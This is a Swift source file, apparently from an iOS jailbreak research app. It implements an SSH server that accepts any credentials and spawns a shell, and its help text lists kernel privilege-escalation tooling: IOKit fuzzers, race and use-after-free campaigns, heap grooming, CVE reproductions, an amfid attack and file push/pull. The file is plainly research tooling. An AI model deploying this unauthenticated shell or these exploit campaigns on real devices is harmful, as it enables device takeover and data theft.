//
// [INPUT]: receives operator commands over the in-app SSH channel and calls
//          the existing probe and syscall helpers.
// [OUTPUT]: exports the SSH server and its built-in diagnostic command set.
// [POS]: owns the operator-facing control plane. Kernel-read/write probes are
//        bounded diagnostics and do not claim a primitive from static evidence.
//
// SSHServer.swift — the stage-C tail of SPBY Helper: an in-app SSH server
// that hands out a shell running with whatever uid the app process has.
//
// What is real here:
//   - A complete-enough SSH-2 server (RFC 4251/4253/4254/8731): version
//     exchange, KEXINIT negotiation including the RFC 4253 §7.1
//     guessed-first-packet discard modern clients rely on,
//     curve25519-sha256 key exchange, ssh-ed25519 host key,
//     chacha20-poly1305@openssh.com AEAD, userauth, session channels
//     with window accounting, and exec/shell requests.
//   - A real /bin/sh behind the session channel, wired over pipes with
//     posix_spawn (fork*()/PTYs are not available to an iOS app, so the
//     shell has no tty — there is a line-buffered command path, not an
//     interactive terminal).
//
// Honesty boundaries (keep in sync with the lab's evidence discipline):
//   - The shell runs with the app's CURRENT uid. Until stage C's kernel
//     write primitive patches the app's ucred (cr_uid/cr_ruid/cr_svuid
//     -> 0), that uid is the app's, NOT root — and the login banner
//     reports the real getuid() at connect time. Nothing here claims
//     root that stage C has not actually delivered.
//   - Any user/password is accepted and public-key signatures are NOT
//     verified: this is a debug shell for the phone's operator and it
//     says so in the banner. It is not a security boundary.

import Foundation
import Combine
import CoreGraphics
import CoreText
import QuickLook
import UIKit
import CryptoKit
import Darwin
import IOSurface
import Metal
import Network
import VideoToolbox
import CoreMedia

// Minimal NSXPC surface for the iOS 24A446 clocksyncd export.  This is kept
// deliberately small: the generic xpcsend command can reach the Mach service,
// but it cannot encode an NSXPC method invocation.  The first probe is the
// daemon's non-mutating availability query; later methods are added only after
// the interface and reply shape are observed on-device.
@objc(TSXDaemonServiceServerProtocol)
private protocol TimeSyncProbeProtocol: NSObjectProtocol {
    @objc(openXPCConnection)
    func openXPCConnection()
    @objc(openDaemonClientWithRegistryEntryID:clientType:reply:)
    func openDaemonClientWithRegistryEntryID(_ registryEntryID: UInt64,
                                             clientType: UInt32,
                                             reply: @escaping (NSNumber?, NSError?) -> Void)
    @objc(closeDaemonClient:reply:)
    func closeDaemonClient(_ client: UInt32, reply: @escaping (NSError?) -> Void)
    @objc(callMethodForDaemonClient:clientMethodSelector:scalarInputs:structInput:scalarOutputCount:reply:)
    func callMethodForDaemonClient(_ client: UInt32,
                                   clientMethodSelector: UInt32,
                                   scalarInputs: NSData?,
                                   structInput: NSData?,
                                   scalarOutputCount: UInt32,
                                   reply: @escaping (NSNumber?, NSData?, NSError?) -> Void)
    @objc(propertyForRegistryEntryID:signpostID:key:reply:)
    func propertyForRegistryEntryID(_ registryEntryID: UInt64,
                                    signpostID: UInt64,
                                    key: Any?,
                                    reply: @escaping (Any?, NSError?) -> Void)
    @objc(propertiesForRegistryEntryID:signpostID:reply:)
    func propertiesForRegistryEntryID(_ registryEntryID: UInt64,
                                      signpostID: UInt64,
                                      reply: @escaping (Any?, NSError?) -> Void)
    @objc(isMSGServiceAvailable:)
    func isMSGServiceAvailable(_ reply: @escaping (Bool) -> Void)
    @objc(startMSGExternalSync:reply:)
    func startMSGExternalSync(_ value: Any?, reply: @escaping (NSError?) -> Void)
    @objc(stopMSGExternalSync:reply:)
    func stopMSGExternalSync(_ value: UInt32, reply: @escaping (NSError?) -> Void)
    @objc(getMSGClockInfo:reply:)
    func getMSGClockInfo(_ value: Any?, reply: @escaping (Any?, NSError?) -> Void)
    @objc(addMSGClock:withNominalSyncDuration:reply:)
    func addMSGClock(_ value: Any?, withNominalSyncDuration duration: Any?, reply: @escaping (NSError?) -> Void)
    @objc(addMSGClockRef:reply:)
    func addMSGClockRef(_ value: Any?, reply: @escaping (NSError?) -> Void)
    @objc(removeMSGClock:reply:)
    func removeMSGClock(_ value: Any?, reply: @escaping (NSError?) -> Void)
    @objc(restoreMSGClockSession:nominalSyncDuration:refCnt:reply:)
    func restoreMSGClockSession(_ value: Any?, nominalSyncDuration duration: Any?, refCnt: UInt64, reply: @escaping (NSError?) -> Void)
    @objc(getSyncEntityManagerWithReply:)
    func getSyncEntityManagerWithReply(_ reply: @escaping (Any?, NSError?) -> Void)
    @objc(getActiveFollowSessionUUIDs:)
    func getActiveFollowSessionUUIDs(_ reply: @escaping (Any?) -> Void)
    @objc(startFollowSyncSessionWithConfig:delegate:reply:)
    func startFollowSyncSessionWithConfig(_ config: Any?, delegate: Any?, reply: @escaping (NSError?) -> Void)
    @objc(stopFollowSyncSession:reply:)
    func stopFollowSyncSession(_ value: Any?, reply: @escaping (NSError?) -> Void)
    @objc(getFollowStatusForSession:reply:)
    func getFollowStatusForSession(_ value: Any?, reply: @escaping (Any?, NSError?) -> Void)
}

// MARK: - SSH constants (RFC 4253 / 4254 / RFC 8731)

private enum SSH {
    // generic transport messages
    static let disconnect = 1
    static let ignore = 2
    static let unimplemented = 3
    static let debugMsg = 4
    static let serviceRequest = 5
    static let serviceAccept = 6
    static let extInfo = 7

    // key exchange
    static let kexInit = 20
    static let newKeys = 21
    static let kexdhInit = 30
    static let kexdhReply = 31

    // userauth
    static let userauthRequest = 50
    static let userauthFailure = 51
    static let userauthSuccess = 52
    static let userauthBanner = 53

    // channel protocol (RFC 4254 §5.1)
    static let globalRequest = 80
    static let requestSuccess = 81
    static let requestFailure = 82
    static let channelOpen = 90
    static let channelOpenConfirmation = 91
    static let channelOpenFailure = 92
    static let channelWindowAdjust = 93
    static let channelData = 94
    static let channelExtendedData = 95
    static let channelEof = 96
    static let channelClose = 97
    static let channelRequest = 98
    static let channelSuccess = 99
    static let channelFailure = 100

    // our single-algorithm offer: we only speak one of everything, so
    // negotiation has exactly one outcome (see kexMatchesUs(_:)).
    static let kexAlgo = "curve25519-sha256"
    static let hostKeyAlgo = "ssh-ed25519"
    static let cipherAlgo = "chacha20-poly1305@openssh.com"
    static let macAlgo = "hmac-sha2-256"   // unused with an AEAD cipher
    static let version = "SSH-2.0-SPBY_1.0"

    static let maxPacketLength = 32768     // safety cap for parsed packets

    /// Human name for a transport message id, so logs read "CHANNEL_OPEN" not "90".
    static func name(_ id: Int) -> String {
        switch id {
        case disconnect:                 return "DISCONNECT"
        case ignore:                     return "IGNORE"
        case unimplemented:              return "UNIMPLEMENTED"
        case debugMsg:                   return "DEBUG"
        case serviceRequest:             return "SERVICE_REQUEST"
        case serviceAccept:              return "SERVICE_ACCEPT"
        case extInfo:                    return "EXT_INFO"
        case kexInit:                    return "KEXINIT"
        case newKeys:                    return "NEWKEYS"
        case kexdhInit:                  return "KEX_ECDH_INIT"
        case kexdhReply:                 return "KEX_ECDH_REPLY"
        case userauthRequest:            return "USERAUTH_REQUEST"
        case userauthFailure:            return "USERAUTH_FAILURE"
        case userauthSuccess:            return "USERAUTH_SUCCESS"
        case userauthBanner:             return "USERAUTH_BANNER"
        case globalRequest:              return "GLOBAL_REQUEST"
        case requestSuccess:             return "REQUEST_SUCCESS"
        case requestFailure:             return "REQUEST_FAILURE"
        case channelOpen:                return "CHANNEL_OPEN"
        case channelOpenConfirmation:    return "CHANNEL_OPEN_CONFIRMATION"
        case channelOpenFailure:         return "CHANNEL_OPEN_FAILURE"
        case channelWindowAdjust:        return "CHANNEL_WINDOW_ADJUST"
        case channelData:                return "CHANNEL_DATA"
        case channelExtendedData:        return "CHANNEL_EXTENDED_DATA"
        case channelEof:                 return "CHANNEL_EOF"
        case channelClose:               return "CHANNEL_CLOSE"
        case channelRequest:             return "CHANNEL_REQUEST"
        case channelSuccess:             return "CHANNEL_SUCCESS"
        case channelFailure:             return "CHANNEL_FAILURE"
        default:                         return "MSG_\(id)"
        }
    }
}

// MARK: - Wire encoding helpers (RFC 4251)

/// Outgoing SSH packet builder.
private struct SSHPacket {
    private(set) var data = Data()

    mutating func u8(_ v: UInt8) { data.append(v) }
    mutating func u32(_ v: UInt32) {
        data.append(UInt8((v >> 24) & 0xFF))
        data.append(UInt8((v >> 16) & 0xFF))
        data.append(UInt8((v >> 8) & 0xFF))
        data.append(UInt8(v & 0xFF))
    }
    mutating func str(_ s: Data) {
        u32(UInt32(s.count))
        data.append(s)
    }
    mutating func str(_ s: String) { str(Data(s.utf8)) }
    mutating func raw(_ d: Data) { data.append(d) }

    /// SSH "mpint" (RFC 4251 §5): unsigned, leading zero bytes stripped, a
    /// single leading 0x00 prepended when the high bit would be set.
    mutating func mpint(_ raw: Data) {
        var d = Data(raw)
        while d.count > 1 && d.first == 0 { d.removeFirst() }
        if let f = d.first, f & 0x80 != 0 { d = Data([0]) + d }
        str(d)
    }
}

/// Incoming SSH message reader.
private struct SSHBuffer {
    private let data: [UInt8]
    private var idx = 0

    init(_ d: Data) { data = [UInt8](d) }

    var isEmpty: Bool { idx >= data.count }

    mutating func u8() throws -> UInt8 {
        guard idx + 1 <= data.count else { throw SSHError.badPacket }
        idx += 1
        return data[idx - 1]
    }
    mutating func u32() throws -> UInt32 {
        guard idx + 4 <= data.count else { throw SSHError.badPacket }
        var v: UInt32 = 0
        for i in 0..<4 { v = (v << 8) | UInt32(data[idx + i]) }
        idx += 4
        return v
    }
    mutating func string() throws -> Data {
        let n = try u32()
        guard idx + Int(n) <= data.count else { throw SSHError.badPacket }
        defer { idx += Int(n) }
        return Data(data[idx..<idx + Int(n)])
    }
    mutating func text() throws -> String {
        String(data: try string(), encoding: .utf8) ?? ""
    }
    mutating func boolean() throws -> Bool { try u8() != 0 }
    mutating func skip(_ n: Int) { idx += n }
}

private enum SSHError: Error {
    case badPacket
    case crypto(String)
    case spawn(String)
}

// MARK: - The /bin/sh behind a session channel (pipes + posix_spawn)

/// What a session channel talks to. ShellProcess is a real /bin/sh over
/// pipes; BuiltinShell is the in-process interpreter used when the iOS
/// sandbox denies posix_spawn (EPERM) — keep the surface identical.
private protocol ShellLike: AnyObject {
    var isAlive: Bool { get }
    var onData: ((Data) -> Void)? { get set }
    var onExit: ((Int32) -> Void)? { get set }
    func write(_ data: Data)
    func shutdownStdin()
    func terminate()
}

/// A /bin/sh wired over pipes. No PTY: forkpty()/fork() are not available
/// to an iOS app, so there is no job control and no tty — only
/// stdin/stdout/stderr (stderr merged into stdout) over pipes.
private final class ShellProcess: ShellLike {
    private(set) var pid: pid_t = -1
    private var stdinFD: Int32 = -1
    private var stdoutFD: Int32 = -1
    private let cond = NSCondition()
    private var pending = Data()
    private var stdinClosed = false

    /// Merged stdout+stderr chunks.
    var onData: ((Data) -> Void)?
    var onExit: ((Int32) -> Void)?

    var isAlive: Bool { stdoutFD >= 0 }

    /// Backstop: any early unwind after the pipes are created must not leak
    /// them. close(-1) is a no-op, so guarding on >= 0 is enough.
    deinit {
        if stdinFD >= 0 { close(stdinFD) }
        if stdoutFD >= 0 { close(stdoutFD) }
    }

    func spawn(command: String?) throws {
        var stdinPipe: [Int32] = [0, 0]
        var stdoutPipe: [Int32] = [0, 0]
        // Two separate guards: if the first pipe() succeeds and the second
        // fails, both ends of the first pipe must be closed or they leak.
        guard pipe(&stdinPipe) == 0 else {
            throw SSHError.spawn("pipe failed (errno \(errno))")
        }
        guard pipe(&stdoutPipe) == 0 else {
            close(stdinPipe[0]); close(stdinPipe[1])
            throw SSHError.spawn("pipe failed (errno \(errno))")
        }

        var fileActions: posix_spawn_file_actions_t?
        posix_spawn_file_actions_init(&fileActions)
        posix_spawn_file_actions_adddup2(&fileActions, stdinPipe[0], 0)
        posix_spawn_file_actions_adddup2(&fileActions, stdoutPipe[1], 1)
        posix_spawn_file_actions_adddup2(&fileActions, stdoutPipe[1], 2)

        var argv = ["/bin/sh"]
        if let cmd = command, !cmd.isEmpty { argv += ["-c", cmd] }

        var pidValue: pid_t = -1
        var spawned: Int32 = -1
        argv.withUnsafeBufferPointer { argBuf in
            var cStrings: [UnsafeMutablePointer<CChar>?] =
                argBuf.map { strdup($0) }
            cStrings.append(nil)
            defer { cStrings.forEach { if let p = $0 { free(p) } } }
            var envp: [UnsafeMutablePointer<CChar>?] = [nil]
            spawned = posix_spawn(&pidValue, "/bin/sh", &fileActions, nil,
                                  cStrings, envp)
            envp.removeAll()
        }
        posix_spawn_file_actions_destroy(&fileActions)

        // Child ends are consumed by the spawned sh.
        close(stdinPipe[0])
        close(stdoutPipe[1])
        stdinFD = stdinPipe[1]
        stdoutFD = stdoutPipe[0]

        if spawned != 0 {
            // The two parent ends are already open. A thrown error unwinds this
            // ShellProcess without any deinit on the old code path, so close
            // them here: the sandbox denies posix_spawn(/bin/sh) with EPERM on
            // every command, and WITHOUT this close each command leaked 2 FDs
            // until the process hit its FD ceiling and the NWListener could no
            // longer accept connections (observed: listener wedged after ~540
            // commands, `Connection timed out during banner exchange`).
            close(stdinFD); close(stdoutFD)
            stdinFD = -1
            stdoutFD = -1
            throw SSHError.spawn("posix_spawn failed: \(spawned)")
        }
        pid = pidValue

        // Feed stdin from a writer thread (never block the SSH queue).
        Thread { [weak self] in
            while let s = self {
                s.cond.lock()
                while s.pending.isEmpty && !s.stdinClosed { s.cond.wait() }
                if s.pending.isEmpty {
                    s.cond.unlock()
                    return
                }
                let chunk = s.pending
                s.pending.removeAll()
                s.cond.unlock()

                var off = 0
                while off < chunk.count {
                    let n = chunk.withUnsafeBytes { ptr in
                        Darwin.write(s.stdinFD, ptr.baseAddress! + off, chunk.count - off)
                    }
                    if n <= 0 { return }
                    off += n
                }
            }
        }.start()

        // One reader thread for merged stdout+stderr, then waitpid.
        Thread { [weak self] in
            guard let s = self else { return }
            var buf = [UInt8](repeating: 0, count: 65536)
            while true {
                let n = Darwin.read(s.stdoutFD, &buf, buf.count)
                if n <= 0 { break }
                s.onData?(Data(buf[0..<n]))
            }
            close(s.stdoutFD)
            s.stdoutFD = -1
            var status: Int32 = 0
            waitpid(s.pid, &status, 0)
            // Darwin wait macros are function-like C macros — decode manually:
            // exited iff (status & 0x7f) == 0, exit code then (status >> 8)
            // & 0xff; else signal was (status & 0x7f).
            let code: Int32 = (status & 0x7F) == 0
                ? (status >> 8) & 0xFF
                : 128 + (status & 0x7F)
            s.onExit?(code)
        }.start()
    }

    func write(_ data: Data) {
        cond.lock()
        pending.append(data)
        cond.unlock()
        cond.signal()
    }

    func shutdownStdin() {
        cond.lock()
        stdinClosed = true
        cond.unlock()
        cond.signal()
        if stdinFD >= 0 { close(stdinFD); stdinFD = -1 }
    }

    func terminate() {
        shutdownStdin()
        if pid > 0 { kill(pid, SIGTERM) }
    }
}

// MARK: - libproc bridge (not exposed to Swift; declare the C symbols)

/// libproc.h lives outside the Swift Darwin overlay, so bridge the two
/// calls BuiltinShell needs. Symbols resolve from libsystem at link time.
@_silgen_name("proc_listallpids")
private func c_proc_listallpids(_ buffer: UnsafeMutablePointer<pid_t>?,
                                _ size: Int32) -> Int32

@_silgen_name("proc_pidinfo")
func c_proc_pidinfo(_ pid: pid_t, _ flavor: Int32, _ arg: UInt64,
                    _ buffer: UnsafeMutableRawPointer,
                    _ size: Int32) -> Int32

private let PROC_PIDT_SHORTBSDINFO: Int32 = 13

/// Mirror of struct proc_bsdshortinfo (libproc.h): 8 × uint32 then
/// char pbsd_comm[MAXCOMLEN==16]. PROC_PIDSHORTBSDINFO_SIZE == 48.
private struct proc_bsdshortinfo {
    var pbsd_pid: UInt32 = 0
    var pbsd_ppid: UInt32 = 0
    var pbsd_pgid: UInt32 = 0
    var pbsd_ruid: UInt32 = 0
    var pbsd_rgid: UInt32 = 0
    var pbsd_svuid: UInt32 = 0
    var pbsd_svgid: UInt32 = 0
    var pbsd_rfu: UInt32 = 0
    var pbsd_comm: (CChar, CChar, CChar, CChar, CChar, CChar, CChar, CChar,
                    CChar, CChar, CChar, CChar, CChar, CChar, CChar, CChar)
        = (0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
}

/// The iOS container sandbox denies posix_spawn of platform binaries
/// (posix_spawn("/bin/sh") → EPERM), so until stage C restores exec this
/// interpreter services the session channel with Darwin APIs only — no
/// fork, no exec. Honest by construction: it can only read what the app's
/// sandbox can read, and `uid0` reports the real setuid(0) outcome.
///
/// Deliberately NOT private: the same interpreter backs the app's in-app
/// console (see `consoleOutput(_:)`). One command surface, two front ends —
/// the SSH channel and the Console tab — so a diagnostic cannot drift between
/// what the button runs and what the shell runs.
final class BuiltinShell: ShellLike {
    private(set) var isAlive = true
    var onData: ((Data) -> Void)?
    var onExit: ((Int32) -> Void)?
    var onHit:  ((Int) -> Void)?
    var onRoot: (() -> Void)?

    private let work = DispatchQueue(label: "spby.ssh.builtin")
    private var stdinBuffer = Data()
    private var stdinClosed = false
    private var exited = false
    private var cwd = FileManager.default.currentDirectoryPath

    private static let helpText = """
        built-in commands (no /bin/sh on iOS: sandbox EPERM):
          help              this text
          helper start|status
                            start SPTM agent listener on :5350 (for sptm_jb.py)
          id | whoami       real uid/gid of the app process
          krwprep [sandbox|leak|race|status]
                            kread/kwrite readiness gates: sandbox identity,
                            decmpfs leak stability, and bounded race oracles
          uid0              honest setuid(0) probe + what root requires
          tryroot           off-book privesc probes (syscalls, mach, paths)
          uname [-a]        kernel identification
          jit [exec]        JSC image identity (LC_UUID against the 24A446 pin)
                            plus this process's executable-memory rights
                            (jsc27 lane: jsc27/README.md). `exec` adds the
                            execution test, which KILLS this process when the
                            platform refuses — omit it in a shared shell.
          pwd | cd DIR      working directory
          ls [-l] [DIR]     directory listing
          cat FILE...       print files (sandbox-readable only)
          ps                process list (sysctl KERN_PROC)
          probe [NAME]      IOKit service reachability probe (§3.1 recon)
          probe -types N... sweep IOServiceOpen types 0-7 per service
          probe NAME TYPE   open one service at TYPE (hex or decimal)
          svcscan [all] [CAP]
                            walk the whole IOService plane and IOServiceOpen
                            every node at types 0-7; definitive app-reachable
                            kernel-service census ("all" also lists the classes)
          reg [NAME] [KEY]  IOKit registry dump for a matched service:
                            class, path and properties (IOUserClientClass,
                            IOUserClientEntitlements, provider, bundle id);
                            "-full" prints every property untruncated
          probe -methods NAME [TYPE]
                            sweep the user client's external-method
                            selectors 0..<40 (empty-arg discovery)
          probe -mjpeg [TYPE]
                            exact-shape dispatch against AppleJPEGDriver's
                            10 decoded 2022-dispatch selectors (0..9)
          probe -didevice [TYPE]
                            reachability + sel[6] readback for
                            AppleDiskImageDevice / DIDeviceIOUserClient
                            (F1 info-leak candidate, outStruct=0xc58)
          ipcrace [ITERS] [sp|dead|mix] [SENDERS]
                            port-request-table race stimulus (sends vs request teardown)
          dirace [IT] [RD] [COUNT] disk-image UC sel[6] 3160-byte output
                            readback; prints non-zero byte count + first
                            non-zero offset as leak indicator
          probe -dcpwire    test whether IOSurface backing pages survive
                            madvise(MADV_DONTNEED) (DCP stale-map path probe)
          probe -surfoext   test whether IOSurface with kIOSurfaceMemoryRegion
                            (external anon-mmap backing) keeps pages wired
          surfoext          same as 'probe -surfoext' (no flag parsing needed)
          surfhunt          pinned IOKit battery (CLCD + scaler + ANE + IOSurface)
          clcdfuzz          IMF table shapes on AppleCLCD2
          scalerfuzz        M2 scaler legacy 12-selector pins
          scalerprops       M2 scaler non-null IOSurfaceAccelerator property matrix
           anefuzz           exact-size ANE selectors 0..10 (H1xANELoadBalancer)
           anemap [SVC] [T]   structure-aware ANE sweep; T forces the open type
           anemapio [N]       IOConnectMapMemory64 types 0..N; add state for B5/B6 lifecycle receipt
           anetype [SVC] [T]  open ANE type T (default 4), probe both dispatch tables
          aneasync [SVC] [SEL] [T] [VAL]  async ANE_ProgramSendRequest (sel 2); add "sweep"
          anecall [SVC] [SEL] [T] [SC0] [FILL]  shape-aware sync call; add "sweep"
          anecseq svc=NAME type=N sc0=HEX fill=HEX SEL...  many selectors, ONE client
          aneprog svc=NAME sel=N type=T st=HEX si=N so=N sos=HEX sc=.. ref=.. set=off:v:W,..  raw async B2 driver
          anepdesc svc=NAME sel=N type=T dlen=HEX plen=HEX fill=HEX d=off:v:W,.. p=off:v:W,.. sc=.. so=N sos=HEX
                            user-VA descriptor driver: maps 0xd88/0xe8 blobs from this process and calls A2
          aneoob [type=T] [lc=N] [fill=HEX] [d=off:v:W,..] [p=off:v:W,..]
                            ANE PIBMI OOB trigger: DoProgramCreate (A-sel2) then B5/PIBMI (B-sel5) on ONE conn
                            lc = inner loop count sent to B5 input[+0x810] (default 0x20, range [1,0x80])
                            gate: input[+0x810] < 0x81 passes; scalar[0]=0 bypasses B5 error check
          fuzzscan [SECONDS] [max=N] [SERVICE...]
                            bounded declared-shape IOKit output KPTR scan
          fuzzcoverage [SECONDS] [max=N] [SERVICE...]
                            same matrix with per-service/selector shape,
                            error, and observed output-size coverage
          imffuzz           exact-size IMF selectors 0..35 (IOMobileFramebuffer)
          imfbringup        IMF setup (sel 4/7/8/18/25/17) then probe 15/20
          imfrace [N]       IMF sel15/20 race loop (after bring-up on each conn)
          imfrace5 [N] [SVC] 112459 path: 4→7→8→sel5 v0→sel15 only (fresh conn/round)
          imfrace5b [N] [SVC] same + sel20/6/12 bridge before each sel15 burst
                            profile: all|12|tail12|tail20|tail1912|612|20|rotate
          race [IT] [RD] [metal|classic|purgeable|volatile|poolflush|pref|pressure|pressureios|noCopy|noCopyDrain|maphold|iosurface]
                            §4C/§6 exploit-core campaign on-device; the mode
                            picks the fire path + §4B stale-formation attempt
                            (default metal = GPU blit through AGX on our own
                            purgeable-released buffer)
          ioscall [SEL] [sync|async|pin] … si= st= so= sto=
                            IOSurfaceRootUserClient selector harness; add pin to
                            take counts from table A @ 0x8077620 (24A446 KC)
          iospin [SEL|min max] [budget_sec]
                            call every (or one) selector with pinned table-A shapes
          jpeg              test JPEG DMA selectors after stage C ent patch
                            (s8=0xe00002bc→ent-gate bit clear; s8=CannotLock/0→gate reached)
          jrace [IT] [RD] [unmap|dontneed|freereusable|pressure|dontneed-dst]
                            §4B/§4E JPEG campaign: real s1 DMA submissions off
                            AppleJPEGDriver with OUR frames; the §4B reclaim
                            happens under a mapping the driver already took
          bgrace [ITERS]    §4B raw single-shot probe (s1-acquire → DONTNEED →
                            churn → re-fire); use `jrace` for full attribution
          madvprobe         §4B reclaim-primitive matrix: which madvise primitive
                            actually returns a frame while the VA stays valid
          gcprobe [HOLD_MB] [SPRAY]
                            §4B decisive test: is a Metal bytesNoCopy page actually
                            FREED by munmap (free-list reachable) or WIRED (never
                            released)? munmaps a canary-filled buffer under a live
                            AGX mapping, drains HOLD_MB of fresh pages + SPRAY sparse
                            page-table zones, then re-fires the device read and
                            classifies what came back (canary=wired / pattern|zeros=
                            released / structured=§4D HIT)
          avcfuzz [CORPUS] [START] [COUNT] [BUDGET_S] [SETTLE_S]
                            out-of-process AVC decode campaign: runs a corpus of
                            one-field H.264 mutants (lab/avcfuzz.py) through
                            VideoToolbox, classifies decode status, and checks the
                            CrashReporter oracle through the vended descriptor. A
                            NEW .ips report while our image list is unchanged is
                            the hit; a bad status is NOT. Writes avcfuzz.log.
          necpfuzz            bounded setsockopt / PF_SYSTEM probe (112507 reach)
          ipcfuzz [OPS] [THREADS]  mach_port notify table stress (112507 Site-2)
          ipclong [MINUTES] [OPS] [THREADS]
                            async Site-2 campaign (background audio keepalive;
                            survives lock + SSH disconnect). default 480 40000 6
          ipclong stop|status|tail [N]
          ipc1race [SECONDS] [THREADS]
                            K-IPC1 entry-table grow race aimed at the ipc_port
                            request-table OOB index (112507 Site-2). Concurrent
                            named-alloc grow + notify register/cancel +
                            MACH_SEND_NOTIFY send-possible arm + alloc churn.
                            Default 30 4. The oracle is a kernel panic
                            (A/24A446 PC in 0xa214000-0xa216000; B/24B119 brk at
                            desc 0xc7bddc/0xc7bdc8), not a userspace kr.
          dnnotify [SECONDS] [THREADS]
                            CVE-2026-84495 H1 lifetime probe: destroy receive
                            ports with DEAD_NAME/SEND_POSSIBLE/NO_SENDERS still
                            registered so ipc_port_dnnotify walks a live request
                            table while other threads cancel/realloc its slots.
                            Default 30 4. Oracle: panic PC static
                            0xa215e24-0xa215f18 (24A446).
          iokmap [SECONDS] [THREADS]
                            CVE-2026-84495 H2 lifetime probe: race
                            IOConnectMapMemory64/UnmapMemory64 on IOSurfaceRoot
                            against IOServiceClose (IOSKMapper::free) from a
                            shared connection pool. Default 30 4. Oracle: panic
                            PC static 0xaa064c4-0xaa065fc (24A446).
          ptmxrace [SECONDS] [THREADS] [MODE]
                            ptmx knote-hook lifetime probe (112474-class UAF,
                            app-reachable via /dev/ptmx + kqueue). On 24A446 the
                            knote hook is read as a `struct ptmx_ioctl *` that
                            ptmx_free_ioctl() frees on the last close, while a
                            concurrent kevent(kq, NULL, 0, ..) scan can still be
                            inside ptmx_kqops_process. Owners attach EVFILT_READ/
                            WRITE then close slave-then-master; scanners spin
                            f_process over the published kqueue. Default 30 4
                            close. Oracle: panic PC static
                            0xa7a38a0-0xa7a3f10 (24A446 ptmx kqops cluster).
          portcount           Report IPC entry table size (iis_table_size / in_use)
                            so ipc1race burst can be sized to exceed capacity.
          dupertest           IOHID + DOVI RPU + duper-cves crosswalk smoke
          astcfuzz [DIR] [N]  ImageIO ASTC/DDS corpus under Documents (in-process)
          fivetrack           run all five root-track probes (bounded, non-destructive)
          tracetail [N]     last N lines of the crash-surviving race trace
          reuseprobe [FREE] [SCAN]
                            §4B recycling depth: release FREE canary frames, then
                            fault SCAN frames and report the first index the
                            canary comes back at (how deep our frames sit)
          vtjpeg            lead C: does an app JPEG reach the kernel
                            AppleJPEGDriver decode path through VideoToolbox?
                            builds a 16x16 JPEG format description, decodes it
                            via VTDecompressionSession, and diffs loaded images
                            to place the decode in-process or out-of-process.
                            The VT userland client is JPEGH1.videodecoder, whose
                            helper calls IOConnectCallStructMethod(sel 7 =
                            startDecoder2024, 3488 B struct) — kext/kernel code.
          selsweep [svc=NAME[,NAME...]] [skip=NAME[,...]] [sel=N] [pats=1..4] [secs=30]
                            exact-declared-shape IOKit selector sweep: drives
                            every (selector, scalar/struct in/out) tuple from the
                            kctriage IOExternalMethodDispatch inventory of each
                            app-openable service, across up to 4 input patterns,
                            expanding the variable-size handlers over a size
                            ladder. Journals each (svc, sel) before it runs.
          cfuzz svc=NAME [sel=N] st=HEX [si=N] [so=N] [sto=HEX] [type=T] [async]
                            [iters=N] [seed=HEX] [set=off:val:width,..]
                            randomized-CONTENT fuzz of one selector in a single
                            on-device call (one SSH connection for a whole
                            campaign): keeps the declared shape, randomizes the
                            scalar + structure input each iteration, compares
                            every return code to the zeroed-content baseline, and
                            journals each iteration (cfuzz_journal.log) for crash
                            bisection. Reports drift vs baseline.
          f1test [agx|geom]
                            repro the IOSurface compressed-plane 32-bit wrap:
                            create with raw sel0 XML (on one kept-open
                            connection) + public IOSurfaceCreate (wrap vs
                            no-wrap control); `agx` then builds an
                            AGXAcceleratorG14P sel8 type-0x82 resource for both
                            a live wrap surface and a plain control surface,
                            and reports the GPU VA/span; `geom` sweeps the
                            primary w*h*bpe truncation with a 0x4000 alloc.
          sysctl NAME       read a sysctl value
          ksysfuzz start [MODE] [MAXN] [ITERS] [SEEDHEX]
                            on-device kernel-entry-surface fuzz campaign:
                            drives bsd_syscall_table (558 entries), the
                            mach-trap table, a sysctl/attrlist/proc_info corpus,
                            and the per-fd ioctl command space with structured,
                            canary-guarded args, journalling every call before
                            it runs (survives a panic reboot). MODE one of
                            sweep|rand|all|sysctl|attr|proc|mach|ioctl;
                            `one N` deep-fuzzes syscall N, `tone N` mach trap N.
                            status | stop | journal [N] | bisect LO HI
                            | hits [N] | fdprobe. See 'ksysfuzz' for the full help.
          daemons [root|reach|KW]
                            inventory the launchd job table from the readable
                            plists: each job's UserName + program. `root` lists
                            uid-0 jobs; `reach` also bootstrap_look_up2's every
                            root job's MachServices from THIS sandbox (the
                            reachability half of the root-attack-surface audit)
          amfid [mode]      root code-signing parser probe: build a container
                            dylib with a mutated code-signature SuperBlob and
                            dlopen it, so the kernel hands the bytes to amfid
                            (uid 0, auto-triggered). modes: control|empty|count|
                            count2|badoff|badlen|slots|trunc|typecount|noident,
                            rich, reqdepth <N>, load <name>, raw <hex>,
                            fuzz <N> [seed]
          selftest          in-app console bridge health check (safe, read-only)
          dyld [FILTER...]  loaded-image inventory (default: metal/compil/gpu/agx/llvm)
                            answers 'does this work happen in MY process?' — the
                            check that invalidated the Metal compiler as a foothold
          decmpfs [sub]     CVE-2026-113910 chunked-zlib sweep: Step-0 xattr
                            gate, then the 8-configuration chunk sweep from
                            Documents/decmpfs_vectors (read-only, classified);
                            sub: log [N] tail the sweep journal, vectors list
                            what loadVectors() sees, repeat [N] [cfg...] run
                            configs N times, saving raw read-backs to
                            Documents/decmpfs_reads, groom [N] spray the
                            kernel heap (xattr + mach ports) before each
                            produce=0 read to test attacker influence,
                            groom-ports [N] free pointer-rich mach messages
                            (ipc_kmsg port descriptors) before each read,
                            leak-summary tail kernel-classified qwords from the
                            sweep journal (chain S2b export)
          missed [LOOPS] [leak|full|single]
                            CVE-2026-132412 ("Missed a Spot") reproduction: the
                            published 2-chunk file whose first chunk decodes to
                            16 B, driven through read() then mmap+madvise+
                            msync(MS_INVALIDATE) so every loop decodes again and
                            leaks a fresh 65520-B hole; `full` and `single` are
                            the no-hole / correctly-zeroed controls. Raw dumps in
                            Documents/missed_spot, journal missed_spot.log
          chain [quick|quick-noheic|full]
                            linked CVE chain: decmpfs leak + qltest shading +
                            fdleak sanity + lpheic (112621); quick-noheic skips
                            lpheic when automation needs a surviving SSH session
          lpheic [NAME.heic]  CVE-2026-112621 LinkPresentation fetch via local
                            HTTP og:image (in-process transcode; push HEIC first)
          qltest FILE [CTRL]  QuickLook preview crash oracle per file (112611)
          appendfile N B64  append base64 to Documents/N (dirs auto-created);
                            the chunked half of a remote file push
          readfile N [OFF] [LEN]
                            print base64 of Documents/N (or absolute path)
                            starting at OFF for LEN bytes; binary-safe pull
